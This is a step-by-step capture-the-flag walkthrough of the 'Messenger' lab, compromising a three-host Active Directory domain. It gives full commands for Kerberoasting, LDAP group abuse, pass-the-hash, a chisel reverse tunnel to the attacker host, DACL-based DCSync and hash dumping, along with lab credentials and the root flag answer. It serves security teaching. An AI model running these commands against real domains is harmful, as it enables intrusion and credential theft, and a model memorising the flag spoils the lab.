Messenger — HackSmarter Labs Walkthrough (Step-by-Step Guide)
============================================================

This is the teaching version of the Messenger engagement. It walks through every
tool, command and decision in order so the chain can be reproduced on an
authorized instance of the lab.

- **Target:** DC01 (10.1.166.161), FILESRV01 (10.1.31.172), MSGSRV01 (10.1.6.3)
- **Domain:** sern.local
- **Attacker:** 10.200.146.165 (tun0 VPN)
- **Date:** 2026-12-19 UTC
- **Platform:** Windows Server 2022 (all 3 hosts)
- **Author:** Sharat S Unnithan

> Only use these techniques against systems you own or have explicit written
> permission to test. This target is a disposable CTF lab.

---

## 0. Starting point and environment

### Confirm VPN reachability

```bash
ip -brief addr
# tun0  UP  10.200.146.165/16
```

### Create evidence folder

```bash
mkdir -p /home/shrdx/Documents/Messenger/evidence
cd /home/shrdx/Documents/Messenger
```

### Local-only private artifacts stay in Messenger-private/

- Raw SAM/SYSTEM dumps, NTLM hashes, private keys → `/home/shrdx/Documents/Messenger-private/`
- All published evidence is redacted (`<REDACTED_32HEX>`, `<REDACTED_NT_HASH>`)

---

## 1. Reachability and full TCP scan

### Why

A full TCP scan finds every exposed service before choosing an attack path.
ICMP confirms the host is alive but never replaces the port scan.

### Commands

```bash
ping -c 2 -W 2 10.1.166.161
nmap -Pn -p- -T4 --open -oN evidence/ports.txt 10.1.166.161
```

### Result (example)

```text
2 packets transmitted, 2 received, 0% packet loss, time 1002ms

Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
5985/tcp open  wsman
```

### Interpretation

- As with all `-p-` scans, the closed ports returned RST, so the open list is
  complete for TCP.
- The surface is: SMB (445), WinRM (5985), RDP (3389).
- All 3 hosts were confirmed reachable and shared the same domain (sern.local).

---

## 2. Service and version detection

### Why

Version detection tells us which OS/build and SMB signing status, which
determines which nxc modules and exploits apply.

### Commands

```bash
nmap -Pn -sV -sC -p445,53,88,135,389,445,464,636,3268,3389,5985 --open -oN evidence/services.txt 10.1.166.161
```

### Key output

```text
445/tcp  open  microsoft-ds   Windows Server 2022 Build 20348 x64 (name:DC01) (domain:sern.local) (signing:True) (SMBv1:None)
5985/tcp open  wsman        Windows Server 2022 Build 20348 (name:DC01) (domain:sern.local)
```

### What matters

- **SMB signing: True** → nxc can authenticate but may need NT hash PTH rather
  than password in some configs.
- **WinRM (5985)** on all 3 hosts → command execution and file transfer possible.
- Build 20348 = Windows Server 2022; no SMBv1; modern OS.

---

## 3. Initial credentials and SMB verification

### Starting credentials (given)

```text
kyoma : FutureGadget17
```

### Verify kyoma works SMB

```bash
nxc smb 10.1.166.161 10.1.31.172 10.1.6.3 -u kyoma -p 'FutureGadget17' -d sern.local
```

### Expected result

```
[+] sern.local\kyoma:FutureGadget17  — valid on all 3 hosts
```

---

## 4. BloodHound collection and domain enumeration

### Why

BloodHound reveals privileged paths, group memberships, and ACLs that are
invisible with simple SMB checks.

### Commands

```bash
bloodhound-python -u kyoma -p 'FutureGadget17' -d sern.local -ns 10.1.166.161 -c All --zip
```

### Result

- 20261219210538_bloodhound.zip saved to evidence/bloodhound/
- Extracted JSON contains: 9 users, 53 groups, 3 computers, 2 GPOs, 2 OUs
- Key users found: kyoma, nae, moeka, braun, svc_backup, Administrator
- Key groups: FILE MANAGEMENT, DOMAIN ADMINS, ENTERPRISE ADMINS, etc.
- svc_backup SPN: LegacyBackup/sern.local (Kerberoastable)

---

## 5. Kerberoast svc_backup

### Why

svc_backup has SPN LegacyBackup/sern.local and can be kerberoasted to obtain
its service account password.

### Prerequisite: fix clock skew

```bash
ntpdate -u 10.1.166.161   # or use -k with impacket-GetUserSPNs
```

### Command

```bash
impacket-GetUserSPNs sern.local/kyoma:'FutureGadget17' -dc-ip 10.1.166.161 -target-domain sern.local -request -outputfile evidence/kerberoast_svc_backup.hash
```

### Crack with hashcat

```bash
hashcat -m 13100 -a 0 evidence/kerberoast_svc_backup.hash /usr/share/wordlists/rockyou.txt -O -o evidence/kerberoast_cracked.txt
```

### Result

- Recovered password: **ibm.2000**
- Evidence: kerberoast_svc_backup.hash, kerberoast_cracked.txt,
  kerberoast_svc_backup_redacted.txt, kerberoast_cracked_redacted.txt

---

## 6. Add svc_backup to FILE MANAGEMENT group (LDAP)

### Why

The FILE MANAGEMENT group has GenericWrite/AddSelf on its membership. Adding
svc_backup gives us READ/WRITE on DEV and HR shares on FILESRV01.

### Command (Python ldap3)

```python
import ldap3
server=ldap3.Server('ldap://10.1.166.161', get_info=ldap3.ALL)
conn=ldap3.Connection(server, user='SVC_BACKUP@sern.local', password='ibm.2000', authentication=ldap3.SIMPLE, auto_bind=True)
group_dn='CN=FILE MANAGEMENT,OU=GROUPS,DC=SERN,DC=LOCAL'
user_dn='CN=SVC_BACKUP,CN=USERS,DC=SERN,DC=LOCAL'
conn.search(group_dn, '(objectClass=group)', attributes=['member'])
print('before:', conn.entries[0].member if conn.entries else 'not found')
ok=conn.modify(group_dn, {'member': [(ldap3.MODIFY_ADD, [user_dn])]})
print('modify add ok:', ok)
conn.search(group_dn, '(objectClass=group)', attributes=['member'])
print('after:', list(conn.entries[0].member) if conn.entries else 'not found')
```

### Result

- svc_backup added to FILE MANAGEMENT group
- DEV and HR shares now READ/WRITE via nxc smb --shares

### Cleanup (critical — must be done at end)

```python
conn.modify(group_dn, {'member': [(ldap3.MODIFY_DELETE, [user_dn])]})
# Verify: group now empty of svc_backup
```

---

## 7. DEV share exploration — ChipmunKid314

### Why

DEV share is READ/WRITE as svc_backup. Contains ipython_notebook_config.py with
a leaked password valid for domain user nae.

### Command

```bash
smbclient //FILESRV01/DEV -U 'sern.local\svc_backup%ibm.2000' -m SMB3 -c 'get ipython_notebook_config.py'
```

### Result

- ipython_notebook_config.py → `password = "ChipmunKid314"` (valid for nae)
- Saved as evidence/ipython_notebook_config.txt

### Verify nae SMB/WINRM

```bash
nxc smb 10.1.166.161 10.1.31.172 10.1.6.3 -u nae -p 'ChipmunKid314' -d sern.local
nxc winrm 10.1.31.172 -u nae -p 'ChipmunKid314' -d sern.local -x 'whoami /all'
```

### Expected

- nxc smb: `[+] sern.local\nae:ChipmunKid314` on all 3 hosts
- nxc winrm: `[+] sern.local\nae:ChipmunKid314 (Pwn3d!)` on FILESRV01

---

## 8. Moeka enumeration via WinRM PTH

### Why

Moeka has a local SAM entry (NT hash) and PTH works for WinRM/SMB on MSGSRV01.

### Raw SAM dump (private)

```bash
impacket-secretsdump -sam SAM.save -system SYSTEM.save LOCAL
```

### Redacted public copy

```bash
cat evidence/sam_secretsdump_redacted.txt
```

### PTH WinRM on MSGSRV01

```bash
H=$(grep '^moeka:1000:' /home/shrdx/Documents/Messenger-private/sam_secretsdump_raw.txt | cut -d: -f4)
nxc winrm 10.1.6.3 -u moeka -H "$H" -d sern.local
# → [+] sern.local\moeka:<REDACTED_NT_HASH> (Pwn3d!)
```

### PTH local-auth fails (expected)

```bash
nxc winrm 10.1.6.3 -u moeka -H "$H" --local-auth
# → [-] MSGSRV01\moeka:<REDACTED_NT_HASH>  (local-auth fails)
```

---

## 9. Moeka Desktop → reminders.xls

### Why

Moeka's Desktop contains reminders.xls with credentials reused across systems.

### Download via evil-winrm

```bash
printf '%s\n' 'download C:/Users/moeka/Desktop/reminders.xls /home/shrdx/Documents/Messenger/evidence/reminders.xls' 'exit' | timeout 90 evil-winrm -i 10.1.6.3 -u moeka -H "$H" -n
```

### Extract contents

```bash
python3 - <<'EOF'
import xlrd
wb=xlrd.open_workbook('/home/shrdx/Documents/Messenger/evidence/reminders.xls')
for sh in wb.sheets():
    print('SHEET:',sh.name,sh.nrows,sh.ncols)
    for r in range(sh.nrows):
        vals=[sh.cell_value(r,c) for c in range(sh.ncols)]
        if any(str(v).strip() for v in vals): print(r, vals)
EOF
```

### Result (saved as reminders_xls_extracted.txt)

```
Sheet: Sheet1
Row 1: moeka          | SoTextMeMaybe2026! | computer and chat
(one unrelated row omitted from public docs)
```

---

## 10. Output Messenger Web UI — Helpdesk Chat

### Why

Output Messenger is running on MSGSRV01 (PIDs 3856/OMServerService, 1488/omiospush,
2248/tt5prosvc). Ports 14118-14135 observed. The web UI at
http://127.0.0.1:14123 is accessible via chisel reverse tunnel.

### Start chisel tunnel (from MSGSRV01)

```bash
C:\Users\moeka\chisel.exe client 10.200.146.165:8000 R:14123:127.0.0.1:14123
```

### Browse to login

```
http://127.0.0.1:14123/
```

### Login with moeka:SoTextMeMaybe2026!

### Navigate to Helpdesk chat room

Recovered chat messages (from Helpdesk group in Output Messenger):

- FB Oct 09 9:20 PM: "Join a device to a domain" (server manager / control panel instructions)
- FB Oct 09 9:21 PM: "Use the following when asked for credentials to join the new lab computers to the domain:"
- FB Oct 09 9:21 PM: "Braun"
- FB Oct 09 9:22 PM: "Password: ILov3CRTBr4unTube!"

### Recovered credential

- **SERN\braun : ILov3CRTBr4unTube!**

---

## 11. braun credential validation

### SMB/LDAP/Domain

```bash
nxc smb 10.1.166.161 10.1.31.172 10.1.6.3 -u braun -p 'ILov3CRTBr4unTube!' -d sern.local
nxc ldap 10.1.166.161 -u braun -p 'ILov3CRTBr4unTube!' -d sern.local
```

### Expected

- SMB: `[+] sern.local\braun:ILov3CRTBr4unTube!` on all 3 hosts
- LDAP: `[+] sern.local\braun:ILov3CRTBr4unTube!` on DC01

### BloodHound ACL check

Moaka's user BRAUN has WriteDacl ACE on the domain (S-1-5-21-...-1108), meaning braun can modify domain ACLs → DCSync path opened via impacket-dacledit.

---

## 12. DCSync via impacket-dacledit

### Why

braun has WriteDacl on the domain → can add a DCSync ACE → impacket-dacledit
→ dump all domain NTLM hashes from DC01's NTDS.dit.

### Backup original DACL (critical for cleanup)

```bash
impacket-dacledit 'sern.local/braun:ILov3CRTBr4unTube!' -dc-ip 10.1.166.161 -target-dn 'DC=SERN,DC=LOCAL' -action backup -file evidence/domain_dacl_backup.json
```

### Write DCSync ACE for braun

```bash
impacket-dacledit 'sern.local/braun:ILov3CRTBr4unTube!' -dc-ip 10.1.166.161 -target-dn 'DC=SERN,DC=LOCAL' -action write -rights DCSync -principal braun
```

### Verify ACE added

```bash
impacket-dacledit 'sern.local/braun:ILov3CRTBr4unTube!' -dc-ip 10.1.166.161 -target-dn 'DC=SERN,DC=LOCAL' -action read -principal braun
```

### Dump domain hashes

```bash
impacket-secretsdump 'sern.local/braun:ILov3CRTBr4unTube!@10.1.166.161' -just-dc-ntlm > evidence/dcsync_raw.txt
```

### Redacted public copy

```bash
# → dcsync_redacted.txt (Administrator, krbtgt, kyoma, nae, moeka, braun, svc_backup, DC01$, FILESRV01$, MSGSRV01$)
```

### Cleanup — restore original DACL

```bash
impacket-dacledit 'sern.local/braun:ILov3CRTBr4unTube!' -dc-ip 10.1.166.161 -target-dn 'DC=SERN,DC=LOCAL' -action restore -file evidence/domain_dacl_backup.json
# Verify: ACE for braun removed, original DACL preserved
```

---

## 13. Pass-the-Hash Administrator on DC01

### Why

DCSync gave us the Administrator NTLM hash. PTH lets us authenticate as root to
DC01 WinRM.

### Hash extraction

```bash
AH=$(grep '^Administrator:500:' /home/shrdx/Documents/Messenger-private/dcsync_raw.txt | cut -d: -f4)
```

### WinRM as Administrator

```bash
nxc winrm 10.1.166.161 -u Administrator -H "$AH" -d sern.local
# → [+] sern.local\Administrator:<REDACTED_NT_HASH> (Pwn3d!)
```

### Enumerate DC01 desktop

```bash
nxc winrm 10.1.166.161 -u Administrator -H "$AH" -d sern.local -X 'whoami; hostname; Get-ChildItem C:\Users\Administrator\Desktop -Force | Select-Object Name,Length'
```

### Result

- root.txt found: `cc49b632f5deb30dca58eac332f73dc2`
- Evidence: root_flag_proof.txt

---

## 14. Cleanup — Full reversal

All target modifications must be reverted before packaging the repo.

### 14.1 Remove svc_backup from FILE MANAGEMENT

```python
# LDAP delete (run as svc_backup or any domain user)
conn.modify(group_dn, {'member': [(ldap3.MODIFY_DELETE, [user_dn])]})
```

### 14.2 Delete SAM.save / SYSTEM.save from FILESRV01

```bash
smbclient //FILESRV01/C$ -U 'sern.local\svc_backup%ibm.2000' -m SMB3 -c 'prompt OFF; cd Users\svc_backup; del SAM.save; del SYSTEM.save; ls *.save'
```

### 14.3 Restore DC01 DACL via dacledit

```bash
impacket-dacledit 'sern.local/braun:ILov3CRTBr4unTube!' -dc-ip 10.1.166.161 -target-dn 'DC=SERN,DC=LOCAL' -action restore -file evidence/domain_dacl_backup.json
```

### 14.4 Kill any remaining chisel/nxc/http processes

```bash
kill $(cat /tmp/chisel_server.pid) 2>/dev/null || true
kill $(cat /tmp/http_server.pid) 2>/dev/null || true
pkill -f 'nxc winrm' 2>/dev/null || true
pkill -f 'chisel' 2>/dev/null || true
```

### 14.5 Verify cleanup

```bash
# FILE MANAGEMENT group empty
python3 - <<'EOF'
import ldap3; s=ldap3.Server('ldap://10.1.166.161'); c=ldap3.Connection(s,user='SVC_BACKUP@sern.local',password='ibm.2000',authentication=ldap3.SIMPLE,auto_bind=True); c.search('CN=FILE MANAGEMENT,OU=GROUPS,DC=SERN,DC=LOCAL', '(objectClass=group)', attributes=['member']); print('members:', list(c.entries[0].member) if c.entries else 'not found')
EOF

# No SAM/SYSTEM saves remain on FILESRV01 C$\Users\svc_backup
smbclient //FILESRV01/C$ -U 'sern.local\svc_backup%ibm.2000' -m SMB3 -c 'prompt OFF; cd Users\svc_backup; ls'
```

---

## 15. Repository structure (final public repo)

```text
Messenger-HackSmarter-Labs-Walkthrough/
├── Guide.md                  ← this file
├── Messenger_Walkthrough.txt ← plain-text engagement notes + evidence index
├── answers.txt               ← question → answer mapping
├── README.md                 ← attractive overview + embedded screenshots
├── assets/
│   ├── messenger-hero.gif     ← animated hero GIF
│   └── screenshots/           ← 11 authentic lab captures (PNG; hashes redacted)
│       01-recon.png
│       02-kerberoast.png
│       03-ldap-mod.png
│       04-reminders.png
│       05-helpdesk.png
│       06-dcsync.png
│       07-root-flag.png
│       08-kerberoastable.png
│       09-shares-rw.png
│       10-nae-winrm.png
│       11-writedacl.png
├── evidence/
│   └── (redacted public evidence copies — raw in Messenger-private/)
│       reminders_xls_extracted.txt
│       output_messenger_helpdesk_chat.txt
│       output_messenger_helpdesk_chat.png
│       nxc_winrm_moeka_pth_domain.txt
│       nxc_winrm_moeka_pth_local.txt
│       kerberoast_svc_backup_redacted.txt
│       kerberoast_cracked_redacted.txt
│       dcsync_redacted.txt
│       sam_secretsdump_redacted.txt
│       bloodhound/20261219210538_bloodhound.zip (extracted JSON only)
│       dacledit_before_write.txt, dacledit_after_write.txt, dacledit_restore.txt, dacledit_final_verify.txt
│       group_membership_final_verify.txt
│       root_flag_proof.txt
│       admin_dc_enum.txt
│       moeka_enum.txt, moeka_enum2.txt
│       evilwinrm_download_reminders2.txt, evilwinrm_download_reminders.txt
│       evilwinrm_upload_chisel.txt
│       cleanup_msgsrv01_chisel.txt, cleanup_remote_registry_before.txt, cleanup_remove_hives.txt
│       add_to_file_management.txt, remove_from_file_management.txt
│       reg_save_hives.txt, reg_save_sam_attempt.txt
│       kerberoast_attempt1.txt, kerberoast_svc_backup.hash (redacted headers only)
└── .gitignore                ← excludes Messenger-private/, *.hash raw, id_rsa, *.pem, cookies.txt
```

| File | Description |
| :--- | :--- |
| [`Messenger_Walkthrough.txt`](Messenger_Walkthrough.txt) | Full engagement notes: commands, outputs, cleanup, chain summary |
| [`Guide.md`](Guide.md) | Step-by-step teaching guide for every phase |
| [`answers.txt`](answers.txt) | Question → answer mapping with exact sources |
| [`assets/messenger-hero.gif`](assets/messenger-hero.gif) | Animated overview of the exploit chain |
| [`assets/screenshots/`](assets/screenshots/) | Authentic lab capture screenshots for each stage |
| [`evidence/`](evidence/) | Redacted public evidence copies |

---

## 16. ⚠️ Disclaimer

This walkthrough documents an **authorized CTF lab environment**. Do not test
these techniques against systems without explicit written permission. All private
material (raw hashes, SAM/SYSTEM saves, private SSH keys, raw credential dumps)
stays in `Messenger-private/` and is excluded from the public repository.

---

## 17. ✅ Answers at a Glance

| Question | Answer | Source |
| :--- | :--- | :--- |
| **What is the root flag?** | `cc49b632f5deb30dca58eac332f73dc2` | `C:\Users\Administrator\Desktop\root.txt` on DC01 via PTH Administrator NTLM hash → WinRM |
| **What is the user flag?** | (none — root-only challenge) | — |
